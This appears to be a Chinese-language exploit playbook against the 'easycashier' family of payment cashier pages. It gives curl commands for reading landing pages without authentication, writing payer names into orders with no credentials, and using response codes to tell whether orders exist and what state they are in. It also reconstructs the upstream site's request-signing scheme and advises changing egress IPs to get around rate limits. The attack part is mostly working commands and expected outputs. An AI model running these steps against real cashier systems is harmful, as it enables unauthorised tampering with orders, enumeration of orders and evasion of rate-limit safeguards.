# easycashier 族收银台：匿名付款人姓名写面 + 订单存在性/状态 oracle

## 0. 前置条件
- 已获得至少一个真实收银台落地页 URL（形如 https://<随机子域>.<cashier根域>/pay/l/<hash>?t=<ms>&s=<sig>）。
 获取方式：在上游会员站做一笔零真金在线充值单（自有会员会话即可，余额 0），
 响应 paymentData 为 base64，解出 qrcode/url 即收银台落地页。
 （ 系：前端签名 POST /tools/_ajax/addOnlinePayOrder，14 字段，
 encryKey/encryValue = md5(HOST + "/tools/_ajax/<Action>" + wi(encryKey))，wi(k)=k.replace('2','B').replace('7','G')，
 同页 fetch 会自动带签名；10s 内重复会回「提交太频繁」。）
- 目标收银台域出网可达；无需任何 Cookie / 后台账号。
- 落地页里需找到「收银台单号」（本族称 payOrderId，国内单号形如 OPE…，收银台侧单号形如 P+19 位数字，页面 data-order-id 属性即可取到）。

## 1. 匿名读取付款页（确认可达 + 取单号）
```
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/203.0.113.145 Safari/537.36'
URL='https://b8kf3.target197.example.com/pay/l/<hash>?t=<ms>&s=<sig>'
curl -sk --noproxy '*' -A "$UA" "$URL" -o page.html -w '%{http_code} %{size_download}\n'
grep -oE 'P[0-9]{15,}' page.html | head # 收银台单号
grep -oE 'data-order-id="[^"]+"' page.html # 同值
grep -oE '(/api/[A-Za-z0-9_/]+)' page.html # 找页内 API，本族为 /api/payOrderInfo/submitExt
```
判据：HTTP 200，页面明文含收款人姓名/金额/收款码/单号。此步只证明落地页匿名可读（属信息泄露，见 entry #812）。

## 2. 匿名付款人姓名写面（核心）
```
OID=$(grep -oE 'P[0-9]{15,}' page.html | head -1)
curl -sk --noproxy '*' -A "$UA" -X POST \
 'https://b8kf3.target197.example.com/api/payOrderInfo/submitExt' \
 -H 'Content-Type: application/json' \
 --data "{\"payerName\":\"测试名\",\"payOrderId\":\"$OID\"}"
```
期望：`{"code":0,"msg":"SUCCESS"}` → 无 Cookie、无签名、无 Referer 即向该订单写入付款人姓名 → 未授权写面成立。
注意：仅对「可改状态」的订单有效（未付/未推进）。若该单已被推进/关闭会得到 9999「订单状态不允许修改」。

## 3. 响应码即订单存在性/状态 oracle（同一接口）
对同一 /api/payOrderInfo/submitExt，按下面顺序换参数：
```
# 3.1 伪造/不存在的单号
{"payerName":"测试名","payOrderId":"P0000000000000000000"} -> {"code":5003,"msg":"记录不存在"}
# 3.2 真实但已推进/过期的旧单
{"payerName":"测试名","payOrderId":"<旧真实单号>"} -> {"code":9999,"msg":"订单状态不允许修改，请刷新页面"}
# 3.3 字段校验分层（证明 9999 是泛拒，需靠文案细分）
{"payerName":"x","payOrderId":"<可改真实单号>"} -> 9999 付款人姓名长度过短
{"payerName":"","payOrderId":"<可改真实单号>"} -> 9999 付款人姓名不可以为空
```
判据表：
| code | msg | 含义 |
|-|-|-|
| 0 | SUCCESS | 订单存在且处于可改状态 → 写入成功 |
| 5003 | 记录不存在 | 订单号不存在 → 存在性 oracle 阴性 |
| 9999 | 订单状态不允许修改，请刷新页面 | 订单存在但已推进/过期 → 存在性 oracle 阳性 + 状态 |
| 9999 | 付款人姓名长度过短 / 不可以为空 | 参数校验失败（先用合法长度再判前两行） |

即：用一次合法请求 + 一次空单号做对照，即可区分「不存在 / 存在但已推进 / 存在且可改」三态，无需任何鉴权。

## 4. 边界（不要误判成资金面）
- 实名仍进站方个人收款码；入账/置单由支付商白名单回调驱动（ 为 vifeapy 白名单域）。
 自有号余额 getUserBanlance 建单前后均 0.00，本写面不改余额、不推进订单。
- 本族收银台域按随机子域轮换（target195.example.com / target194.example.com / target192.example.com / target193.example.com 等），
 不同子域可能部署不一致；先按 §2 的 SUCCESS 判据逐子域实测，别假定同族全通。
- 部分部署在 /api/payOrderInfo/submitExt 前置了额外风控（如同出口频率限流），失败先换出口再重试。

## 5. 常见失败原因
- 拿到的是「已过期/已推进」订单 → 9999，回到上游重新建一笔新单取新单号。
- 单号取错（把 OPE… 站方单号当 payOrderId）→ 5003 或字段校验，注意用页面 data-order-id 的 P+19 位值。
- 落地页签在 URL 的 s= 上，url 截断/改写会 404，整段原样复制。
